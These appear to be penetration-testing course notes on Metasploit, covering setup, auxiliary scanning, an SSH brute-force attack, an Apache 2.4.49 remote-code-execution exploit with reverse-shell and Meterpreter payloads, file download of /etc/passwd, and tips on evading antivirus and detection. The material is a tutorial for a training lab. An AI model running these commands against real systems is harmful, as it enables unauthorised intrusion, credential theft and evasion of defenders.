# 🛠️ Metasploit Framework – Getting Started

## 📚 Learning Objectives

- Set up and navigate Metasploit
- Use **auxiliary** modules (for scanning, enumeration, etc.)
- Use **exploit** modules (for attacking vulnerable services)

---

## 🧰 What Is Metasploit?

Metasploit is an **open-source exploit development and post-exploitation framework** maintained by Rapid7. It's widely used in penetration testing for:

- Exploit launching
- Payload generation
- Information gathering
- Post-exploitation
- Session management
- Automation

🆓 Included in Kali Linux as `metasploit-framework`.

---

## 🔧 Setup: Initialize Metasploit Database

```bash
sudo msfdb init
```

➡ Creates PostgreSQL DB + schema for MSF.

Enable the DB service at boot:
```bash
sudo systemctl enable postgresql
```

---

## 🚀 Launch Metasploit Console

```bash
sudo msfconsole
```

To suppress the banner:
```bash
sudo msfconsole -q
```

Confirm database connection:
```bash
msf6 > db_status
[*] Connected to msf. Connection type: postgresql.
```

---

## 📂 Workspaces

Use **workspaces** to separate findings per assessment.

```bash
workspace          # Show all
workspace -a NAME  # Add new workspace
workspace NAME     # Switch
```

🧪 Example:
```bash
workspace -a pen200
```

---

## 🔍 Scanning With db_nmap

Scan a target and store results in the database:

```bash
db_nmap -A 192.168.50.202
```

→ Automatically populates:

- `hosts`
- `services`
- `vulns` (if detected)
- `notes`
- `loot`

---

## 📈 View Hosts & Services

```bash
hosts
services
services -p 8000   # Filter by port
```

---

## 🧱 Metasploit Modules Overview

Modules = Building blocks for all actions  
Types:
- **exploit**: code to gain access
- **auxiliary**: scanning, fuzzing, info gathering
- **payload**: shell, meterpreter, etc.
- **post**: post-exploitation
- **encoder**: obfuscate payloads
- **nop**: No-Operation instructions
- **evasion**: AV evasion tactics

```bash
show -h         # List all module types
search keyword  # Search modules
use <module>    # Load module
show options    # Show module parameters
```

Example:
```bash
use auxiliary/scanner/ftp/ftp_version
```

---

## 🧠 Summary

| Feature        | Usage                              |
|----------------|-------------------------------------|
| `msfdb init`   | Sets up the PostgreSQL database     |
| `msfconsole`   | Starts the MSF CLI                  |
| `workspace`    | Creates or switches workspaces      |
| `db_nmap`      | Runs Nmap + stores results in DB    |
| `hosts`        | Shows discovered hosts              |
| `services`     | Shows open services                 |
| `use`          | Activates a module                  |
| `show`         | Displays available modules/options  |
| `search`       | Finds relevant modules              |

---

🔜 **Next:** We'll dive deeper into **auxiliary** and **exploit** modules for real-world offensive scenarios.


# 🧪 Metasploit – Auxiliary Modules

## 🔍 What Are Auxiliary Modules?

Auxiliary modules perform **non-exploit** functions:
- Scanning & enumeration
- Fuzzing
- Credential brute-forcing
- Info gathering
- Vulnerability checks

📁 Module hierarchy examples:
- `auxiliary/scanner/ftp/ftp_version`
- `auxiliary/gather/`
- `auxiliary/fuzzers/`

---

## 📂 Listing Modules

List all auxiliary modules:

```bash
show auxiliary
```

Search for specific ones, e.g., SMB-related:

```bash
search type:auxiliary smb
```

---

## 🎯 Example 1: Detect SMB Version

### 🔎 Search + Use Module

```bash
search type:auxiliary smb
use 56  # or use auxiliary/scanner/smb/smb_version
```

View module info and required options:

```bash
info
show options
```

### 🔧 Set Options (Manual + DB-Based)

Manually:
```bash
set RHOSTS 192.168.50.202
```

From DB:
```bash
services -p 445 --rhosts
```

### 🚀 Run the Module

```bash
run
```

✅ Output includes SMB version and host fingerprint data.

Check if Metasploit logged vulns:
```bash
vulns
```

---

## 🔐 Example 2: SSH Brute-Force Attack

Search SSH-related modules:

```bash
search type:auxiliary ssh
use 15  # ssh_login module
show options
```

Set up a dictionary attack:

```bash
set USERNAME george
set PASS_FILE /usr/share/wordlists/rockyou.txt
set RHOSTS 192.168.50.201
set RPORT 2222
```

Run the attack:

```bash
run
```

✅ On success:
- Metasploit logs the credentials
- Opens a live SSH session

Check saved credentials:

```bash
creds
```

---

## 🧠 Summary

| Feature       | Command / Purpose                                 |
|---------------|---------------------------------------------------|
| List modules  | `show auxiliary`                                  |
| Search        | `search type:auxiliary smb`                       |
| Use module    | `use <name/index>`                                |
| Show options  | `show options` / `info`                           |
| Set params    | `set <OPTION> <value>`                            |
| DB-powered    | `services -p <port> --rhosts`                     |
| Execute       | `run`                                             |
| Vulns view    | `vulns`                                           |
| Saved creds   | `creds`                                           |

---

📌 Auxiliary modules are great for:
- Recon
- Enumeration
- Vulnerability checks
- Password attacks
- Protocol fingerprinting

🧭 Next: We'll explore **Exploit Modules** and how to use them for gaining access.

# 💥 Metasploit – Exploit Modules (21.1.3)

## 🎯 Purpose

Metasploit's exploit modules are used to **gain code execution** on vulnerable systems. MSF includes over 2200 tested and categorized exploit modules.

These are commonly used after:
- Info gathering
- Vulnerability scans
- Identifying a known CVE

---

## 🛠 Workflow Overview

1. **Create new workspace** for isolation:
   ```bash
   workspace -a exploits
   ```

2. **Search for a CVE** or app version:
   ```bash
   search Apache 2.4.49
   ```

3. **Choose the exploit module**:
   ```bash
   use 0
   info
   ```

4. **Understand the module before firing**:
   - `ioc-in-logs`: Will logs be generated?
   - `artifacts-on-disk`: Will it leave traces?
   - `repeatable-session`: Can you re-run?
   - `check supported`: Can we verify vuln before exploiting?

---

## 📦 Example: Apache 2.4.49 RCE (CVE-2021-42013)

### 🔍 Search and Select

```bash
search Apache 2.4.49
use exploit/multi/http/apache_normalize_path_rce
```

### 🔧 Set Payload and Parameters

```bash
set payload linux/x64/shell_reverse_tcp
set LHOST 192.168.119.2
set RPORT 80
set SSL false
set RHOSTS 192.168.50.16
```

Verify settings:

```bash
show options
```

### 🚀 Launch Exploit

```bash
run
```

Metasploit will:
- Check if target is vulnerable
- Start a reverse shell listener
- Execute the payload
- Spawn an interactive shell

---

## 🗂 Managing Sessions

Once a shell is opened:

```bash
# Background session
^Z
# Confirm: y

# List sessions
sessions -l

# Reattach
sessions -i 2

# Kill session
sessions -k 2
```

To launch in background directly (useful in multi-host attacks):

```bash
run -j
```

---

## 📚 Key Concepts

| Term       | Meaning                                                           |
|------------|-------------------------------------------------------------------|
| Payload    | What code to run after exploit succeeds (e.g., reverse shell)     |
| LHOST      | Listener host (attacker machine)                                  |
| LPORT      | Listener port (default: 4444)                                     |
| Target     | Specific platform version (OS, arch, etc.)                        |
| Session    | Active shell opened via payload                                   |
| Job        | Backgrounded module or handler                                    |

---

## 🧠 Tips for Real Engagements

- Always **review module info** (`info`) before use
- Use `check` if supported to avoid unnecessary noise
- Change `LPORT` if firewalls block default (4444)
- Be mindful of **forensics (logs, disk artifacts)**
- Manage sessions to track multiple shells cleanly

---

## ✅ Summary: Exploiting with Metasploit

```bash
workspace -a exploits
search <cve or app>
use <module>
set payload <type>
set LHOST / LPORT / RHOSTS / RPORT
run or run -j
sessions -l / -i / -k
```

> 📌 Next up: We'll cover **Payloads** and how they shape post-exploit control.


# 🎯 Metasploit Payloads – Staged vs Non-Staged (21.2.1)

## 🧠 Concept Overview

### 🔹 Non-Staged Payloads
- All-in-one shellcode (exploit + full payload)
- **More stable**, but **larger in size**
- Useful when space isn't an issue

### 🔹 Staged Payloads
- Sent in **two parts**:
  1. Small **stub (stage 1)** connects back
  2. **Larger stage 2** payload is delivered post-exploitation
- Helps bypass AV and **fits in smaller buffers**
- Slightly less stable than non-staged

---

## 🧪 Practical Example: Apache RCE (CVE-2021-42013)

### Step 1 – List Compatible Payloads
```bash
show payloads
```
📌 Look for these in output:
- `shell/reverse_tcp` → **staged**
- `shell_reverse_tcp` → **non-staged**

> The `/` is a hint it's **staged**!

---

### Step 2 – Set Staged Payload
```bash
set payload linux/x64/shell/reverse_tcp
```

### Step 3 – Run Exploit
```bash
run
```

Expected output:
```
[*] Sending stage (38 bytes) to 192.168.50.16
[*] Command shell session 3 opened (192.168.119.4:4444 -> 192.168.50.16:35536)
```

✔️ We landed a shell with only 38 bytes used in the first stage!

---

## 🔎 Summary Table

| Type        | Delivered In | Size     | Stealth   | Stability | Ideal Use Case                     |
|-------------|--------------|----------|-----------|-----------|------------------------------------|
| Non-staged  | Single shot  | Large    | Lower     | Higher    | Large buffer, stable shell needed  |
| Staged      | Two stages   | Small    | Higher    | Medium    | Small buffer, evade AV             |

---

## 🧩 Notes
- Metasploit **auto-handles** staged payloads.
- For restricted environments (like AV, WAF, or limited buffers), **staged** is often the only viable route.
- For reliability, **non-staged** is preferred when space allows.

> ⚙️ Tip: If you're unsure which to use, try both. Use `show payloads` to explore compatibility.

---

## 🔜 Coming Next
We'll explore **Meterpreter payloads**, a more powerful post-exploitation agent built into Metasploit.

# 🧠 Metasploit: Meterpreter Payloads (21.2.2)

## 🔍 What is Meterpreter?

- Advanced Metasploit payload loaded **in-memory**
- Supports **encrypted** communication
- Dynamically extensible with **modules**, **post-exploitation tools**, and more
- Cross-platform (Windows, Linux, macOS, Android)

> 📦 **Default payload for serious post-exploitation operations**

---

## 🔀 Staged vs Non-Staged Meterpreter

- All Meterpreter payloads are technically **staged** (require download of full binary)
- `meterpreter/reverse_tcp` – *Staged*: Initial stub + downloads Meterpreter
- `meterpreter_reverse_tcp` – *Non-Staged*: Full payload sent up front

📌 Use **non-staged** when:
- Bandwidth is constrained
- You want **less noise** during delivery
- You’ll reuse payloads across targets

---

## 🚀 Setup: Launching Meterpreter via Apache RCE

### 1. List Compatible Payloads
```bash
show payloads
```

### 2. Use Non-Staged Meterpreter Payload
```bash
set payload linux/x64/meterpreter_reverse_tcp
```

### 3. Confirm and Set Options
```bash
show options
set LHOST <your Kali IP>
set LPORT 4444
```

### 4. Exploit
```bash
run
```

> ✅ You should now land in a `meterpreter >` session!

---

## 🛠️ Basic Meterpreter Commands

### 🧱 System Info
```bash
sysinfo
getuid
```

### 💻 Shell Access via Channels
```bash
shell              # start a shell
^Z                 # background the shell
channel -l         # list all active channels
channel -i 1       # interact with specific channel
```

### 📁 File Transfer
```bash
lcd /home/kali/Downloads         # set local dir
download /etc/passwd            # pull file
upload /usr/bin/tool /tmp/      # push file
```

---

## 🔐 Encrypted Meterpreter: HTTPS Payload

### Use HTTPS Reverse Payload
```bash
set payload linux/x64/meterpreter_reverse_https
```

- Traffic over HTTPS (harder to inspect or detect)
- Set `LURI` for multi-handler route separation (optional)

### Run Exploit
```bash
run
```

Expected output:
```
[*] Meterpreter session 5 opened (HTTPS)
```

> 🎯 Good for **evading detection** during post-exploitation

---

## 🧠 Summary: Why Meterpreter Rocks

| Feature            | Benefit                          |
|--------------------|----------------------------------|
| In-memory          | No disk footprint                |
| Encrypted          | Secure, stealthy comms           |
| Channels           | Handle multiple shells easily    |
| File ops, pivoting | Full post-exploitation toolbox   |
| Cross-platform     | Works on Linux, Windows, etc.    |

---

## ⚠️ Real-World Tips

- Use raw TCP shell **first** if AV/EDR is active
- Switch to Meterpreter **after AV evasion** is done
- Keep sessions organized using `sessions -l` and `channel -l`

---

📌 *Next Up*: We'll explore how to **generate payload executables** for delivery outside Metasploit.


